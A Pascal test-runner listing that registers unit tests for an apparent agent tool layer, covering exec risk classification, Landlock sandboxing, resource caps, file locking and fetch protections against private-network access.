  T.Test('R779 terminal op-names single-source', @TestTerminalOpNamesSingleSource);
  T.Test('R780 terminal json-keys single-source', @TestTerminalJsonKeysSingleSource);
  T.Test('R781 terminal err single-source', @TestTerminalErrSingleSource);
  T.Test('R782 terminal input-keys single-source', @TestTerminalInputKeysSingleSource);
  T.Test('R783 exec error single-source', @TestExecErrorSingleSource);
  T.Test('R784 exec cmd-validation single-source', @TestExecCmdValidationSingleSource);
  T.Test('R785 exec reviewer-denied single-source', @TestExecReviewerDeniedSingleSource);
  T.Test('R786 exec denied-limit single-source', @TestExecDeniedLimitSingleSource);
  T.Test('R787 exec oom-exit single-source', @TestExecOomExitSingleSource);
  T.Test('R788 exec output-limited single-source', @TestExecOutputLimitedSingleSource);
  T.Test('R789 exec limit-base single-source', @TestExecLimitBaseSingleSource);
  T.Test('R790 exec in-keys single-source', @TestExecInKeysSingleSource);
  T.Test('R791 exec cls-names single-source', @TestExecClsNamesSingleSource);
  T.Test('R792 exec which-keys single-source', @TestExecWhichKeysSingleSource);
  T.Test('R793 exec overflow-names single-source', @TestExecOverflowNamesSingleSource);
  T.Test('R794 exec probe-names single-source', @TestExecProbeNamesSingleSource);
  T.Test('R795 exec verdict-approve single-source', @TestExecVerdictApproveSingleSource);
  T.Test('R796 exec risk-rm single-source', @TestExecRiskRmSingleSource);
  T.Test('R797 exec risk-rmroot single-source', @TestExecRiskRmRootSingleSource);
  T.Test('R798 exec risk-disk single-source', @TestExecRiskDiskSingleSource);
  T.Test('R799 exec risk-fork single-source', @TestExecRiskForkSingleSource);
  T.Test('R800 exec risk-power single-source', @TestExecRiskPowerSingleSource);
  T.Test('R801 exec risk-dropdb single-source', @TestExecRiskDropDbSingleSource);
  T.Test('R802 exec risk-del single-source', @TestExecRiskDelSingleSource);
  T.Test('R803 exec risk-winfmt single-source', @TestExecRiskWinFmtSingleSource);
  T.Test('R804 exec risk-invoke single-source', @TestExecRiskInvokeSingleSource);
  T.Test('R805 terminal cursor-sep single-source', @TestTerminalCursorSepSingleSource);
  T.Test('R806 exec limit-default single-source', @TestExecLimitDefaultSingleSource);
  T.Test('R807 exec limit-tail single-source', @TestExecLimitTailSingleSource);
  T.Test('R808 exec sandbox-unavailable single-source', @TestExecSandboxUnavailableSingleSource);
  T.Test('H3 landlock spec args layout', @TestLandlockSpecArgsLayout);
  T.Test('R809 exec offloaded-hint single-source', @TestExecOffloadedHintSingleSource);
  T.Test('R810 exec landlock-flag single-source', @TestExecLandlockFlagSingleSource);
  T.Test('R811 exec landlock-ro single-source', @TestExecLandlockRoSingleSource);
  T.Test('R812 terminal tool-name single-source', @TestToolTerminalNameSingleSource);
  T.Test('R813 exec cls-sep-len single-source', @TestExecClsSepLenSingleSource);
  T.Test('R814 terminal caps single-source', @TestTerminalCapsSingleSource);
  T.Test('R815 fs binary-refused single-source', @TestFsBinaryRefusedSingleSource);
  T.Test('R816 fs missing-field single-source', @TestFsMissingFieldSingleSource);
  T.Test('R817 flock reason-texts single-source', @TestFlockReasonTextsSingleSource);
  T.Test('R818 fetch loopback-literal single-source', @TestFetchLoopbackLiteralSingleSource);
  T.Test('M9 fetch max_bytes pushed to transport', @TestFetchMaxBytesPushedToTransport);
  T.Test('H13 literal intranet v4-mapped v6', @TestNetLiteralIntranetV4MappedV6);
  T.Test('R931 fetch dns postcheck blocks private', @TestR931FetchDnsPostcheckBlocksPrivate);
  T.Test('R931 fetch redirect same-host only', @TestR931FetchRedirectSameHostOnly);
  T.Test('R931 fetch redirect dns recheck', @TestR931FetchRedirectDnsRecheck);
  T.Test('R819 git no-repo single-source', @TestGitNoRepoTextSingleSource);
  T.Test('R820 lsp jsonrpc-version single-source', @TestLspJsonRpcVersionSingleSource);
  T.Test('K13 fixtures', @TestK13Fixtures);
  T.Test('K2.1 jsonscalar single source', @TestK21JsonScalarSingleSource);
  T.Test('K3 fetch preregistered spec', @TestK3FetchRegistered);
  T.Test('E3 flock mode', @TestFlockModeOf);
  T.Test('E3 flock read shared', @TestFlockReadShared);
  T.Test('E3 flock write exclusive', @TestFlockWriteExclusive);
  T.Test('E3 flock write priority', @TestFlockWritePriority);
  T.Test('E3 flock cancel timeout', @TestFlockCancelTimeout);
  T.Test('T5 flock writer starvation blocked', @TestFlockWriterStarvationBlocked);
  T.Test('T5 flock cancel no phantom', @TestFlockCancelNoPhantom);
  T.Test('E3 flock normalize', @TestFlockNormalize);
  T.Test('D2-T9 flock slot reuse', @TestFlockSlotReuse);
  T.Test('T3 fuzzy dot backslash', @TestFuzzyDotBackslash);
  T.Test('T4 line ending leaf', @TestLineEndingLeaf);
  T.Test('T4 patch eol preserve', @TestPatchEolPreserve);
  T.Test('L6 exec mem/cpu resolve deny (codeServer888 §5b)', @TestExecMemCpuResolveDeny);
  T.Test('L6 exec mem cap kills child real (codeServer888 §5b)', @TestExecMemCapKillsChildReal);
  T.Test('L6 exec max-output/cpu-min linkage (codeServer888 §5b)', @TestExecMaxOutputCpuMin);
  T.Test('E deny and cpu-cap single source', @TestExecDenyAndCpuCapSingleSource);
  T.Test('E quota plumbing tri-state (T-E9)', @TestExecQuotaPlumbing);
  T.Test('F oom grade resolve deny (M14-L6 F-B)', @TestExecOomGradeResolveDeny);
  T.Test('F exec overflow offload (M14-L6 F-E)', @TestExecOverflowOffload);
  T.Test('F exec overflow big output (M14-L6 F-E)', @TestExecOverflowBigOutput);
  T.Test('F exec output limited arm (M14-L6 F-E)', @TestExecOutputLimitedArm);
  T.Test('F approval prefix always (M14-L6 F-F)', @TestExecApprovalPrefixAlways);
  T.Test('R-B36 tool always key/scope', @TestToolAlwaysScope);
  T.Test('T5 exec shell and risk', @TestExecShellAndRisk);
  T.Test('T6 lsp uri and exe', @TestLspUriAndExe);
  T.Test('T7 fetch zone parked', @TestFetchZoneParked);
  T.Test('R753 fetch-error-texts single-source', @TestFetchErrorTextsSingleSource);
  T.Test('T8 write preserves exec', @TestWritePreservesExecBit);
  T.Test('T8 patch devnull', @TestPatchDevNull);
  T.Test('P2-111 converter invoke-nil single-source', @TestConverterInvokeNilText);
  T.Test('P2-112 registry unavailable single-source', @TestRegistryUnavailableText);
  T.Test('P2-113 registry instance-missing single-source', @TestRegistryInstanceMissingText);
  T.Test('P2-114 question prefix single-source', @TestQuestionPrefixSingleSource);
  T.Test('P2-116 question empty-array single-source', @TestQuestionEmptyArraySingleSource);
  T.Test('P2-119 question residual single-source', @TestQuestionResidualSingleSource);
  T.Test('P2-124 question check-suffix single-source', @TestQuestionCheckSuffixSingleSource);
  T.Test('wstools facade injection (ban-first + stamp)', @TestWsToolsFacadeInjection);

  if not T.Run then
    Halt(1);
end.
